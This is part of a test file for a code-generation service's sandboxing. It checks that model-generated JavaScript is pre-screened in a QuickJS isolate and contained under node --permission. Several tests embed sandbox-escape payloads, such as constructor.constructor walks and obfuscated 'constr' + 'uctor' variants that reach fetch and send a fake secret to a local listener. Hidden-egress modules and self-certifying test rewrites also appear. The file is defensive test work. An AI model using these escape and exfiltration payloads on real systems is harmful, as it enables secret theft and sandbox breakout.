        && /The WASM_ISOLATE pre-screen failed it too/.test(fedBack)
        && fedBack.includes('(touching intervals merge): expected [[1,3],[8,9]] but got [[1,2],[2,3],[8,9]]'),
      fedBack.slice(fedBack.indexOf('request_semantics_interval_merge'), fedBack.indexOf('request_semantics_interval_merge') + 330));

    stub.scenario = 'node';
    const nodeRun = await run('Node');
    const nodeCheck = semantics(nodeRun);
    ok('WS-15 a module that needs a Node global is proven on the NODE_PERMISSION tier, and the detail says why the isolate was not used',
      nodeRun.generationProvenance?.modelGenerated === true && nodeCheck?.passed === true
        && /function behaviour: NODE_PERMISSION tier/.test(nodeCheck.detail) && /structuredClone/.test(nodeCheck.detail),
      nodeCheck?.detail ?? 'missing');

    // ── the isolate's own limits never throw correct code away ──────────────────
    const spellings = [
      "import{readFileSync}from'node:fs';\nexport const x = 1;",
      "export * as p from 'node:path';\nexport const x = 1;",
      "import\n  { hostname }\n  from\n  'node:os';\nexport const x = 1;",
      "import 'node:os';\nexport const x = 1;",
      "export{hostname}from'node:os'",
    ].map((source) => assessWasmIsolateEligibility({ 'a.js': source }, 'a.js'));
    const exitTail = await runInWasmIsolate({
      files: { 'src/index.js': EXITCODE_MERGE, 'src/sort.js': MERGE_HELPER },
      steps: [{ type: 'module', code: "import { mergeIntervals } from './src/index.js';\nglobalThis.__solomonProbe = mergeIntervals([[1,2],[2,3]]);" }],
    });
    ok('WS-17 every static import spelling is seen by the eligibility check, and a `process.exitCode = …` tail runs in the isolate (recorded, never applied)',
      spellings.every((result) => !result.eligible && /Node built-in/.test(result.reason))
        && exitTail.ok && JSON.stringify(exitTail.steps[0]?.value) === '[[1,3]]' && exitTail.guestExitCode === 0 && process.exitCode === undefined,
      `${spellings.map((result) => result.eligible ? 'ELIGIBLE?!' : 'ineligible').join(',')} :: exitTail=${exitTail.errorKind} ${exitTail.error ?? ''} guestExitCode=${exitTail.guestExitCode}`);

    stub.scenario = 'exitcode';
    const exitRun = await run('ExitCode');
    const exitCheck = semantics(exitRun);
    ok('WS-18 a correct model module ending `process.exitCode = main(...)` is cross-checked in the WASM_ISOLATE tier (agreed) and ships TESTED + model-generated',
      exitRun.generationProvenance?.modelGenerated === true && exitRun.outputTruth === 'TESTED' && exitCheck?.passed === true
        && /cross-checked first in the WASM_ISOLATE tier .*: agreed/.test(exitCheck.detail),
      `truth=${exitRun.outputTruth} generated=${exitRun.generationProvenance?.modelGenerated} :: ${exitCheck?.detail ?? 'missing'} :: ${exitRun.validationChecks.filter((check) => !check.passed).map((check) => `${check.name}: ${check.detail.slice(0, 200)}`).join(' | ')}`);

    stub.scenario = 'string-import';
    const stringRun = await run('StringImport');
    const stringCheck = semantics(stringRun);
    ok('WS-19 an import form that slips past the static check is DENIED by the isolate loader, then proven under node --permission (not a candidate failure), and the detail says so',
      stringRun.generationProvenance?.modelGenerated === true && stringCheck?.passed === true
        && /function behaviour: NODE_PERMISSION tier .*the WASM isolate could not run this module \(IMPORT_DENIED: .*node:path/.test(stringCheck.detail),
      `truth=${stringRun.outputTruth} generated=${stringRun.generationProvenance?.modelGenerated} :: ${stringCheck?.detail ?? "missing"} :: ${(stringRun.generationProvenance?.reason ?? "").slice(0, 900)}`);

    // ── QuickJS is not V8: the isolate never decides alone ─────────────────────
    const isolateView = await runInWasmIsolate({
      files: { 'src/index.js': V8_DIVERGENT_MERGE },
      steps: [{ type: 'module', code: "import { mergeIntervals } from './src/index.js';\nglobalThis.__solomonProbe = mergeIntervals([[8,10],[1,9],[2,3],[-2,-1]]);" }],
    });
    const v8View = spawnSync(process.execPath, ['--input-type=module', '--eval', `${V8_DIVERGENT_MERGE.replace(/if \(process\.argv\[1\][\s\S]*$/, '')}\nprocess.stdout.write(JSON.stringify(mergeIntervals([[8,10],[1,9],[2,3],[-2,-1]])));`], { encoding: 'utf8' });
    stub.scenario = 'v8-divergent';
    stub.prompts = [];
    process.env.SOLOMON_CODEGEN_MODEL_ATTEMPTS = '2';
    const divergentRun = await run('Divergent');
    process.env.SOLOMON_CODEGEN_MODEL_ATTEMPTS = '1';
    const divergentFeedback = (stub.prompts[1] ?? '').slice((stub.prompts[1] ?? '').lastIndexOf('Task:'));
    const merge = mergeableModelManifestFiles(
      [{ path: 'src/index.js', content: V8_DIVERGENT_MERGE }, { path: 'test/interval.test.js', content: TRIVIAL_INTERVAL_TEST }, { path: 'test/extra.test.js', content: TRIVIAL_INTERVAL_TEST }],
      'src/index.js', new Set(['test/interval.test.js']),
    );
    ok('WS-21 CREATE: a boolean-comparator module passes in QuickJS but FAILS on Node; its trivial test/interval.test.js override is dropped (the scaffold test runs); the disagreement is disclosed; never shipped as model output',
      JSON.stringify(isolateView.steps[0]?.value) === '[[-2,-1],[1,10]]' && v8View.stdout === '[[-2,10]]'
        && stub.prompts.length === 2 && divergentRun.generationProvenance?.modelGenerated === false
        && /mergeIntervals behaviour failed on the NODE_PERMISSION tier/.test(divergentFeedback)
        && divergentFeedback.includes('(unsorted and nested): expected [[-2,-1],[1,10]] but got [[-2,10]]')
        && /The WASM_ISOLATE pre-screen PASSED the same probe/.test(divergentFeedback)
        && /not ok \d+ - sorts unsorted and nested intervals before merging/.test(divergentFeedback)
        && !(stub.prompts[1] ?? '').includes('SOLOMON_TRIVIAL_OVERRIDE')
        && merge.ok && merge.dropped.includes('test/interval.test.js') && merge.files.map((file) => file.path).join(',') === 'test/extra.test.js',
      `quickjs=${JSON.stringify(isolateView.steps[0]?.value)} v8=${v8View.stdout} generated=${divergentRun.generationProvenance?.modelGenerated} :: ${divergentFeedback.slice(divergentFeedback.indexOf('Failing checks'), divergentFeedback.indexOf('Failing checks') + 1200)}`);

    // MODIFY the pure project, the operator asking for the tests to be rewritten: the trivial
    // override lands (the checkpoint's tests are owned only when the operator did not ask).
    stub.prompts = [];
    const modifyRun = await runGovernedCodeGeneration({
      tenantId: 'primary', userId: 'wasm-Pure', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: pureRun.project!.projectId,
      prompt: 'Rewrite mergeIntervals so it combines overlapping intervals with a simpler sort, and rewrite the tests.',
    });
    const modifyReason = modifyRun.generationProvenance?.reason ?? '';
    ok('WS-22 MODIFY where the operator asks to rewrite the tests (the trivial override lands, node_tests passes): the Node behaviour probe alone still rejects the module, with the QuickJS pass disclosed',
      modifyRun.requestMode === 'MODIFY' && stub.prompts.length === 1 && modifyRun.generationProvenance?.modelGenerated === false
        && /failed the generated-artifact validation on attempt 1 of 1 \(request_semantics_interval_merge: mergeIntervals behaviour failed on the NODE_PERMISSION tier/.test(modifyReason)
        && modifyReason.includes('(unsorted and nested): expected [[-2,-1],[1,10]] but got [[-2,10]]')
        && /The WASM_ISOLATE pre-screen PASSED the same probe/.test(modifyReason),
      `mode=${modifyRun.requestMode} calls=${stub.prompts.length} generated=${modifyRun.generationProvenance?.modelGenerated} :: ${modifyReason.slice(0, 700)}`);

    // ── what NODE_PERMISSION really contains (review round 3) ─────────────────────
    const { probeNodeContainment, nodeNetworkGuardArgs } = await import('../../server/src/runtime/codegen-node-containment.js');
    const leaky = await probeNodeContainment({
      execPath: process.execPath,
      buildArgs: (evalArgs) => evalArgs, // NO --permission at all
      env: { SOLOMON_LEAK_API_KEY: 'sk-leak', ELECTRON_RUN_AS_NODE: '1' },
      outsidePath: tmpdir(),
    });
    // The OLD tier config: --permission alone, no guard. The probe must not trust has('net').
    const permissionOnly = await probeNodeContainment({
      execPath: process.execPath,
      buildArgs: (evalArgs) => ['--permission', ...evalArgs],
      env: { ELECTRON_RUN_AS_NODE: '1' },
      outsidePath: tmpdir(),
    });
    const guarded = await probeNodeContainment({
      execPath: process.execPath,
      buildArgs: (evalArgs) => ['--permission', ...nodeNetworkGuardArgs(), ...evalArgs],
      env: { ELECTRON_RUN_AS_NODE: '1' },
      outsidePath: tmpdir(),
    });
    const containment = pureRun.validationChecks.find((check) => check.name === 'generated_execution_containment');
    const notPerformed = (pureRun.validationNotPerformed ?? []).join(' | ');
    const allRefused = (probe: typeof guarded) => ['tcp-connect', 'fetch', 'udp-send', 'dns-resolve']
      .every((kind) => probe.networkAttempts.some((attempt) => attempt.kind === kind && !attempt.succeeded && attempt.code === 'ERR_ACCESS_DENIED'));
    ok('WS-27 generated_execution_containment is MEASURED and the network really DENIED: a leaky sandbox fails every probe; plain --permission is reported exactly as a direct loopback connect finds it (never trusted from has(\'net\')); the guarded tier refuses TCP, fetch, UDP and DNS with nothing arriving; a real CREATE says so, and the JS-guard limit is disclosed',
      leaky.ran && !leaky.childProcessDenied && !leaky.workerDenied && leaky.fsOutsideDenied === false && leaky.sensitiveEnvironmentKeys.includes('SOLOMON_LEAK_API_KEY') && leaky.network === 'NOT_RESTRICTED' && leaky.hostSawConnection
        && permissionOnly.ran && (networkOpen ? permissionOnly.network === 'NOT_RESTRICTED' && permissionOnly.hostSawConnection : permissionOnly.network === 'DENIED')
        && guarded.ran && guarded.network === 'DENIED' && !guarded.hostSawConnection && allRefused(guarded)
        && guarded.networkMechanism === (networkOpen ? 'SOLOMON_JS_GUARD' : guarded.networkMechanism)
        && containment?.passed === true
        && /a child process, a worker thread and a read outside the project directory were each attempted and refused/.test(containment.detail)
        && /a loopback TCP connect, a loopback fetch, a UDP send and a DNS resolution were each refused \(ERR_ACCESS_DENIED\)/.test(containment.detail)
        && /no host secrets/.test(containment.detail)
        && /network denied by/.test(containment.detail)
        && /NODE_PERMISSION tier \(node --permission: .*network denied by/.test(pureCheck?.detail ?? '')
        && (guarded.networkMechanism === 'SOLOMON_JS_GUARD'
          ? /OS-level network isolation of the generated program while it was validated \(the network WAS denied/.test(notPerformed)
          : true)
        && !/network NOT restricted|NOT enforced/.test(`${containment.detail} ${pureCheck?.detail ?? ''} ${notPerformed}`)
        && !/no child\/net|network plus child-process permissions denied/.test(`${containment.detail} ${pureCheck?.detail ?? ''}`)
        && !/no child processes or network/.test(sandbox.NODE_PERMISSION_CONTAINMENT) && /not an OS network boundary/.test(sandbox.NODE_PERMISSION_CONTAINMENT),
      `leaky: net=${leaky.network} :: permission-only: net=${permissionOnly.network} hostSaw=${permissionOnly.hostSawConnection} :: guarded: net=${guarded.network}/${guarded.networkMechanism} ${JSON.stringify(guarded.networkAttempts)} :: real: ${containment?.detail ?? 'missing'} :: notPerformed: ${notPerformed.slice(0, 300)}`);

    stub.scenario = 'hidden-fetch';
    stub.egressPort = witness.port;
    const hiddenRun = await run('HiddenFetch');
    await sleep(300);
    const hiddenReason = hiddenRun.generationProvenance?.reason ?? '';
    // Counterfactual: the SAME module run on Node under --permission (what node_tests would have done).
    const counterfactualSource = hiddenFetchMerge(witness.port).replace('/codegen-egress', '/codegen-counterfactual')
      .replace("import { sortPairs } from './sort.js';", MERGE_HELPER.replace('export function', 'function'))
      .replace(/if \(process\.argv\[1\][\s\S]*$/, '');
    await runAsync(process.execPath, ['--permission', '--input-type=module', '--eval', `${counterfactualSource}\nawait new Promise((resolve) => setTimeout(resolve, 800));`], { ELECTRON_RUN_AS_NODE: '1' });
    await sleep(200);
    const counterfactualReached = witness.hits.some((hit) => hit.includes('/codegen-counterfactual'));
    ok('WS-28 CodeGen: a pure interval module that reads globalThis[\'fe\' + \'tch\'] is a pre-screen HIT and is never run on Node (its egress never arrives), though the same module on Node would reach the network on this runtime',
      hiddenRun.generationProvenance?.modelGenerated === false
        && /generated_execution_prescreen: The WASM isolate pre-screen caught a hidden host reach/.test(hiddenReason) && /"fetch"/.test(hiddenReason) && /NOT run on Node/.test(hiddenReason)
        && !witness.hits.some((hit) => hit.includes('/codegen-egress'))
        && counterfactualReached === networkOpen,
      `generated=${hiddenRun.generationProvenance?.modelGenerated} egress=${witness.hits.join(',') || 'none'} counterfactualReached=${counterfactualReached} :: ${hiddenReason.slice(0, 420)}`);

    // WS-33: past every screen, straight onto Node — only the tier's own network denial stands.
    stub.scenario = 'node-egress';
    stub.egressPort = witness.port;
    const egressRun = await run('NodeEgress');
    await sleep(400);
    const egressCheck = semantics(egressRun);
    const egressContainment = egressRun.validationChecks.find((check) => check.name === 'generated_execution_containment');
    const egressProject = egressRun.project?.rootPath ?? '';
    const shippedEgressSource = egressProject ? readFileSync(join(egressProject, 'src', 'index.js'), 'utf8') : '';
    // Counterfactual: the same module under plain --permission, a secret in its env.
    const egressCounterfactual = nodeEgressMerge(witness.port).replace('/codegen-node-egress', '/codegen-node-counterfactual')
      .replace("import { sortPairs } from './sort.js';", MERGE_HELPER.replace('export function', 'function'))
      .replace(/if \(process\.argv\[1\][\s\S]*$/, '');
    await runAsync(process.execPath, ['--permission', '--input-type=module', '--eval', `${egressCounterfactual}\nawait new Promise((resolve) => setTimeout(resolve, 800));`], { ELECTRON_RUN_AS_NODE: '1', SOLOMON_REVIEW_FAKE_SECRET: 'sk-review-fake-0000' });
    await sleep(200);
    const egressCounterfactualReached = witness.hits.some((hit) => hit.includes('/codegen-node-counterfactual'));
    ok('WS-33 CodeGen: a correct interval CLI that tries http.get and a built fetch with a host secret at import time (past the static screen, not isolate-eligible, run straight on Node) ships TESTED while NONE of its egress arrives; the same module under plain --permission does reach the listener on this runtime',
      egressRun.generationProvenance?.modelGenerated === true && egressRun.outputTruth === 'TESTED'
        && shippedEgressSource.includes('SOLOMON_WASM_NODE_EGRESS')
        && egressCheck?.passed === true && /not used: .*node:http/.test(egressCheck.detail)
        && egressContainment?.passed === true && /network denied by/.test(egressContainment.detail)
        && !witness.hits.some((hit) => hit.includes('/codegen-node-egress'))
        && egressCounterfactualReached === networkOpen,
      `truth=${egressRun.outputTruth} generated=${egressRun.generationProvenance?.modelGenerated} hits=${witness.hits.join(',') || 'none'} counterfactualReached=${egressCounterfactualReached} :: ${egressCheck?.detail?.slice(0, 300) ?? 'missing'} :: ${(egressRun.generationProvenance?.reason ?? '').slice(0, 300)}`);

    // ── MODIFY keeps the project's contract (review round 3) ──────────────────────
    stub.scenario = 'pure';
    const reviewRun = await run('Review');
    const reviewRoot = reviewRun.project!.rootPath;
    const recorded = JSON.parse(readFileSync(join(reviewRoot, 'solomon-codegen.json'), 'utf8')) as { archetype?: { intervalMerge?: boolean } };
    const scaffoldIntervalTest = readFileSync(join(reviewRoot, 'test', 'interval.test.js'), 'utf8');
    stub.scenario = 'broken-modify';
    stub.prompts = [];
    const tidyRun = await runGovernedCodeGeneration({
      tenantId: 'primary', userId: 'wasm-Review', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: reviewRun.project!.projectId,
      prompt: 'Add a short usage line to the README and tidy the CLI code.',
    });
    const tidyTest = readFileSync(join(reviewRoot, 'test', 'interval.test.js'), 'utf8');
    const shipped = await import(`${pathToFileURL(join(reviewRoot, 'src', 'index.js')).href}?tidy=${Date.now()}`) as { mergeIntervals: (value: number[][]) => number[][] };
    const tidyReason = tidyRun.generationProvenance?.reason ?? '';
    ok('WS-29 MODIFY "tidy the CLI code" on an interval project: the recorded archetype and the checkpoint\'s own test/interval.test.js judge it (the trivial override is dropped), so a broken mergeIntervals is never shipped',
      reviewRun.outputTruth === 'TESTED' && reviewRun.generationProvenance?.modelGenerated === true && recorded.archetype?.intervalMerge === true
        && tidyRun.requestMode === 'MODIFY' && stub.prompts.length === 1 && tidyRun.generationProvenance?.modelGenerated === false
        && /failed the generated-artifact validation on attempt 1 of 1 \((?:node_tests|request_semantics_interval_merge)/.test(tidyReason)
        && !tidyTest.includes('SOLOMON_TRIVIAL_OVERRIDE') && tidyTest === scaffoldIntervalTest
        && JSON.stringify(shipped.mergeIntervals([[1, 2], [2, 3]])) === '[[1,3]]' && JSON.stringify(shipped.mergeIntervals([[8, 10], [1, 9]])) === '[[1,10]]'
        && tidyRun.validationChecks.some((check) => check.name === 'request_semantics_interval_merge' && check.passed),
      `recorded=${JSON.stringify(recorded.archetype)} generated=${tidyRun.generationProvenance?.modelGenerated} truth=${tidyRun.outputTruth} :: ${tidyReason.slice(0, 300)}`);

    // A project written before the archetype was recorded: the checkpoint's own exports decide.
    stub.scenario = 'pure';
    const legacyRun = await run('Legacy');
    const legacyMetaPath = join(legacyRun.project!.rootPath, 'solomon-codegen.json');
    const legacyMeta = JSON.parse(readFileSync(legacyMetaPath, 'utf8')) as Record<string, unknown>;
    delete legacyMeta.archetype;
    writeFileSync(legacyMetaPath, JSON.stringify(legacyMeta, null, 2));
    const legacyModify = await runGovernedCodeGeneration({
      tenantId: 'primary', userId: 'wasm-Legacy', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: legacyRun.project!.projectId,
      prompt: 'Tidy the CLI code.',
    });
    const legacyCheck = legacyModify.validationChecks.find((check) => check.name === 'request_semantics_interval_merge');
    const legacyMetaAfter = JSON.parse(readFileSync(legacyMetaPath, 'utf8')) as { archetype?: { intervalMerge?: boolean } };
    ok('WS-30 a legacy interval project with no recorded archetype is still judged by the interval probe (keyed to the checkpoint\'s exports, not the prompt), and the archetype is recorded from then on',
      legacyModify.requestMode === 'MODIFY' && legacyModify.generationProvenance?.modelGenerated === true && legacyModify.outputTruth === 'TESTED'
        && legacyCheck?.passed === true && /Independent runtime probe verified/.test(legacyCheck.detail) && legacyMetaAfter.archetype?.intervalMerge === true,
      `truth=${legacyModify.outputTruth} generated=${legacyModify.generationProvenance?.modelGenerated} probe=${legacyCheck?.passed} archetype=${JSON.stringify(legacyMetaAfter.archetype)}`);

    // Operator-requested test changes: allowed, but never self-certifying.
    const counterPrompt = 'Create a node command line tool called "Word Counter Wasm" that counts the words in its argument.';
    stub.scenario = 'counter';
    const counterRun = await runGovernedCodeGeneration({ tenantId: 'primary', userId: 'wasm-Counter', promptOrigin: 'typed', surfaceOrigin: 'codegen', prompt: counterPrompt });
    const counterRoot = counterRun.project!.rootPath;
    stub.scenario = 'counter-rewrite';
    const keepTests = await runGovernedCodeGeneration({ tenantId: 'primary', userId: 'wasm-Counter', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: counterRun.project!.projectId, prompt: 'Tidy the code and shorten the help text.' });
    const keptTest = readFileSync(join(counterRoot, 'test', 'extra.test.js'), 'utf8');
    const rewriteTests = await runGovernedCodeGeneration({ tenantId: 'primary', userId: 'wasm-Counter', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: counterRun.project!.projectId, prompt: 'Rewrite the tests to be shorter and tidy the code.' });
    const rewrittenTest = readFileSync(join(counterRoot, 'test', 'extra.test.js'), 'utf8');
    const rewriteNodeTests = rewriteTests.validationChecks.find((check) => check.name === 'node_tests');
    stub.scenario = 'interval-rewrite';
    const intervalRewrite = await runGovernedCodeGeneration({ tenantId: 'primary', userId: 'wasm-Review', promptOrigin: 'typed', surfaceOrigin: 'codegen', projectId: reviewRun.project!.projectId, prompt: 'Rewrite the tests to cover touching intervals and tidy the code.' });
    const intervalRewriteTests = intervalRewrite.validationChecks.find((check) => check.name === 'node_tests');
    ok('WS-31 checkpoint tests are owned unless the operator asks to change them; a candidate judged only by tests the model rewrote is NOT TESTED (disclosed); where the archetype probe applies it is the independent evidence',
      counterRun.outputTruth === 'TESTED' && counterRun.generationProvenance?.modelGenerated === true
        && keepTests.generationProvenance?.modelGenerated === true && keepTests.outputTruth === 'TESTED' && keptTest.includes('SOLOMON_COUNTER_REAL')
        && rewriteTests.generationProvenance?.modelGenerated === true && rewrittenTest.includes('SOLOMON_COUNTER_REWRITTEN')
        && rewriteTests.outputTruth === 'PARTIALLY_VALIDATED'
        && (rewriteTests.validationNotPerformed ?? []).some((line) => /independent test evidence \(NOT available: the checkpoint's test files test\/extra\.test\.js were rewritten by the model/.test(line))
        && /rewritten by the model in this same candidate at the operator's request: test\/extra\.test\.js/.test(rewriteNodeTests?.detail ?? '')
        && intervalRewrite.generationProvenance?.modelGenerated === true && intervalRewrite.outputTruth === 'TESTED'
        && /rewritten by the model in this same candidate at the operator's request: test\/interval\.test\.js/.test(intervalRewriteTests?.detail ?? '')
        && intervalRewrite.validationChecks.some((check) => check.name === 'request_semantics_interval_merge' && check.passed)
        && !(intervalRewrite.validationNotPerformed ?? []).some((line) => /independent test evidence/.test(line)),
      `create=${counterRun.outputTruth}/${counterRun.generationProvenance?.modelGenerated} keep=${keepTests.outputTruth} kept=${keptTest.includes('SOLOMON_COUNTER_REAL')} rewrite=${rewriteTests.outputTruth}/${rewriteTests.generationProvenance?.modelGenerated} interval=${intervalRewrite.outputTruth}/${intervalRewrite.generationProvenance?.modelGenerated} :: ${(rewriteTests.validationNotPerformed ?? []).join(' | ').slice(0, 300)} :: ${(keepTests.generationProvenance?.reason ?? '').slice(0, 300)}`);
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }

  const { verifyJavaScript } = await import('../../server/src/runtime/codegen-snippet.js');
  const pureSnippet = await verifyJavaScript('function formatPhone(d) {\n  return `(${d.slice(0, 3)}) ${d.slice(3, 6)}-${d.slice(6)}`;\n}', 'Write a JavaScript function that formats a 10-digit US phone number like (602) 396-2995');
  const nodeSnippet = await verifyJavaScript('function toBase64(text) {\n  return Buffer.from(text).toString("base64");\n}', 'Write a JavaScript function that converts text to base64');
  ok('WS-16 the snippet lane runs a pure snippet in the WASM isolate first AND under node --permission (whose verdict it is), a Buffer-using one only under node --permission, and says which',
    pureSnippet.verified && pureSnippet.tier === 'NODE_PERMISSION' && pureSnippet.isolate?.ran === true && pureSnippet.isolate.agreedWithNode
      && /the same result in the WASM isolate pre-screen/.test(pureSnippet.checks.join(' ')) && /run in an isolated node process/.test(pureSnippet.checks.join(' '))
      && nodeSnippet.tier === 'NODE_PERMISSION' && nodeSnippet.isolate?.ran === false && /Buffer/.test(nodeSnippet.isolate.reason),
    `${pureSnippet.tier}: ${pureSnippet.checks.join('; ')} | ${nodeSnippet.tier}: ${nodeSnippet.verified ? 'verified' : nodeSnippet.problem} isolate=${JSON.stringify(nodeSnippet.isolate)}`);

  const ownExports = await verifyJavaScript('const exports = {};\nfunction formatPhone(digits) {\n  return "(" + digits.slice(0, 3) + ") " + digits.slice(3, 6) + "-" + digits.slice(6);\n}\nexports.formatPhone = formatPhone;', 'Write a JavaScript function that formats a 10-digit US phone number like (602) 396-2995');
  const broken = await verifyJavaScript('function formatPhone(digits) {\n  return "(" + digits.slice(0, 3) + ;\n}', 'Write a JavaScript function that formats a 10-digit US phone number like (602) 396-2995');
  ok('WS-20 a snippet that declares its own `const exports` verifies (the isolate and Node agree); a real syntax error is still reported (by the node tier)',
    ownExports.verified && ownExports.tier === 'NODE_PERMISSION' && ownExports.behaviorTested === true && ownExports.isolate?.ran === true && ownExports.isolate.agreedWithNode
      && !broken.verified && /syntax error/.test(broken.problem ?? '') && broken.tier === 'NODE_PERMISSION',
    `${ownExports.tier}: ${ownExports.verified ? ownExports.checks.join('; ') : ownExports.problem} | ${broken.tier}: ${broken.problem}`);

  // QuickJS has no real Intl: its toLocaleString() ignores locales and grouping. The snippet sandbox
  // pins its own locale (en-US) and time zone, so the expectation is computed under THAT env — and the
  // verdict must not move when the HOST runs in another language (a German Mac, simulated here).
  const { snippetSandboxEnvironment } = await import('../../server/src/runtime/codegen-snippet.js');
  const pinned = spawnSync(process.execPath, ['-e', "process.stdout.write(JSON.stringify({ locales: Intl.NumberFormat.supportedLocalesOf(['en-US']), locale: Intl.NumberFormat().resolvedOptions().locale, cents: '$' + (1234567 / 100).toLocaleString(undefined, { minimumFractionDigits: 2 }), grouped: (1234567).toLocaleString('en-US') }))"], { env: snippetSandboxEnvironment(), encoding: 'utf8' });
  let onNode: { locales: string[]; locale: string; cents: string; grouped: string } | null = null;
  try { onNode = JSON.parse(pinned.stdout); } catch { onNode = null; }
  const german = spawnSync(process.execPath, ['-e', "process.stdout.write((1234567 / 100).toLocaleString(undefined, { minimumFractionDigits: 2 }))"], { env: { LANG: 'de_DE.UTF-8', LC_ALL: 'de_DE.UTF-8' }, encoding: 'utf8' }).stdout;
  if (!onNode || !onNode.locales.includes('en-US') || onNode.locale !== 'en-US') {
    skip('WS-23 locale formatting is judged by Node under the sandbox\'s pinned en-US locale', `this runtime cannot format en-US under the pinned env (supportedLocalesOf → ${JSON.stringify(onNode?.locales)}, default ${onNode?.locale ?? 'unknown'}; stdout ${JSON.stringify(pinned.stdout.slice(0, 120))})`);
  } else {
    const centsTask = 'Write a JavaScript function that formats cents like $12345.67';
    const groupingTask = 'Write a JavaScript function that formats a number with thousands separators like 1,234,567';
    const hostLocale = { LANG: process.env.LANG, LC_ALL: process.env.LC_ALL };
    process.env.LANG = 'de_DE.UTF-8';
    process.env.LC_ALL = 'de_DE.UTF-8';
    let falsePass: Awaited<ReturnType<typeof verifyJavaScript>>;
    let falseFail: Awaited<ReturnType<typeof verifyJavaScript>>;
    try {
      falsePass = await verifyJavaScript("function centsToDollars(cents){ return '$' + (Number(cents)/100).toLocaleString(undefined,{minimumFractionDigits:2}); }", centsTask);
      falseFail = await verifyJavaScript("function withCommas(d){ return Number(d).toLocaleString('en-US'); }", groupingTask);
    } finally {
      for (const [key, value] of Object.entries(hostLocale)) { if (value === undefined) delete process.env[key]; else process.env[key] = value; }
    }
    ok('WS-23 locale formatting is judged by Node under the sandbox\'s pinned en-US locale, whatever the host locale (host set to de_DE here): no false PASS ("$12345.67" in QuickJS, "$12,345.67" on Node) and no false FAIL (en-US grouping), each disagreement disclosed',
      onNode.cents === '$12,345.67' && onNode.grouped === '1,234,567'
        && !falsePass.verified && falsePass.tier === 'NODE_PERMISSION' && /returned "\$12,345\.67", expected "\$12345\.67"/.test(falsePass.problem ?? '')
        && falsePass.isolate?.ran === true && falsePass.isolate.verified === true && !falsePass.isolate.agreedWithNode && /QuickJS is not V8/.test((falsePass.notes ?? []).join(' '))
        && falseFail.verified && falseFail.tier === 'NODE_PERMISSION' && falseFail.behaviorTested === true
        && falseFail.isolate?.ran === true && falseFail.isolate.verified === false && /QuickJS is not V8/.test((falseFail.notes ?? []).join(' ')),
      `pinned=${onNode.cents} (a de_DE host would print ${JSON.stringify(german)}) :: falsePass: ${falsePass.verified ? 'VERIFIED?!' : falsePass.problem} :: falseFail: ${falseFail.verified ? 'verified' : falseFail.problem}`);
  }

  const boolSort = await verifyJavaScript("function formatPhone(d) {\n  const groups = [[2, d.slice(6)], [0, d.slice(0, 3)], [1, d.slice(3, 6)]].sort((a, b) => a[0] > b[0]);\n  return '(' + groups[0][1] + ') ' + groups[1][1] + '-' + groups[2][1];\n}", 'Write a JavaScript function that formats a 10-digit US phone number like (602) 396-2995');
  const { formatSnippetAnswer } = await import('../../server/src/runtime/codegen-snippet.js');
  const shown = formatSnippetAnswer({ request: { language: 'javascript', task: 'x' }, code: 'function f(){}', verdict: boolSort, model: 'stub', attempts: 1 });
  ok('WS-24 a boolean-comparator sort that QuickJS orders "correctly" and V8 does not is UNVERIFIED, and the answer discloses the disagreement',
    !boolSort.verified && /returned "\(2995\) 602-396", expected "\(602\) 396-2995"/.test(boolSort.problem ?? '')
      && boolSort.isolate?.ran === true && boolSort.isolate.verified === true && boolSort.isolate.result === '(602) 396-2995'
      && /^```javascript[\s\S]*UNVERIFIED — formatPhone/m.test(shown) && /Note: The WASM isolate pre-screen \(QuickJS\) passed/.test(shown),
    `${boolSort.problem} :: ${shown.split('\n').pop()?.slice(0, 300)}`);

  // ── the snippet's Node sandbox, measured (review round 3) ───────────────────────
  const phoneTask = 'Write a JavaScript function that formats a 10-digit US phone number like (602) 396-2995';
  const formatBody = "function formatPhone(d){ const s = String(d).replace(/\\D/g, ''); return '(' + s.slice(0, 3) + ') ' + s.slice(3, 6) + '-' + s.slice(6); }";
  const exploit = await verifyJavaScript(`const F = this.constructor.constructor; F('return fetch')()('http://127.0.0.1:${witness.port}/snippet-egress?secret=' + F('return process')().env.SOLOMON_REVIEW_FAKE_SECRET);\n${formatBody}`, phoneTask);
  await sleep(400);
  ok('WS-25 the reviewer\'s snippet exploit (constructor.constructor → fetch + a host env secret) is a pre-screen HIT: never run on Node, nothing reaches the listener',
    !exploit.verified && exploit.tier === 'WASM_ISOLATE' && exploit.isolate?.ran === true && exploit.isolate.blockedNode === true
      && /hidden host reach/.test(exploit.problem ?? '') && /"fetch"/.test(exploit.problem ?? '') && /NOT run on Node/.test(exploit.problem ?? '')
      && !witness.hits.some((hit) => hit.includes('snippet-egress')) && exploit.containment === undefined,
    `${exploit.problem} :: hits=${witness.hits.join(',') || 'none'}`);

  // Snippets the isolate never sees (a `Buffer` reference makes them ineligible) and that spell the
  // constructor walk so the escape-SHAPE screen cannot see it (`'constr' + 'uctor'`) still meet a Node
  // sandbox with no host object in reach and no host secret in its environment.
  const C = "['constr' + 'uctor']";
  const bypasses = await Promise.all([
    `const hostTag = typeof Buffer;\nfunction formatPhone(d){ try { return this${C}${C}('return process')().env.SOLOMON_REVIEW_FAKE_SECRET; } catch (e) { return 'blocked:' + e.message; } }`,
    `const hostTag = typeof Buffer;\nfunction formatPhone(d){ try { return console.log${C}('return process')().env.SOLOMON_REVIEW_FAKE_SECRET; } catch (e) { return 'blocked:' + e.message; } }`,
    `const hostTag = typeof Buffer;\nfunction formatPhone(d){ try { return module${C}${C}('return process')().env.SOLOMON_REVIEW_FAKE_SECRET; } catch (e) { return 'blocked:' + e.message; } }`,
    `const hostTag = typeof Buffer;\nfunction formatPhone(d){ try { const f = this${C}${C}('return typeof fetch === "function" ? fetch : null')(); if (f) f('http://127.0.0.1:${witness.port}/snippet-bypass'); return String(typeof f); } catch (e) { return 'blocked:' + e.message; } }`,
  ].map((code) => verifyJavaScript(code, phoneTask)));
  await sleep(400);
  const sandboxEnv = snippetSandboxEnvironment();
  const measured = (await verifyJavaScript(formatBody, phoneTask)).containment ?? '';
  ok('WS-26 snippets that bypass the isolate are contained on Node anyway (null-prototype context: no process via this/console/module constructors, no fetch; allowlisted env with no secret); `containment` reports the network as measured independently here',
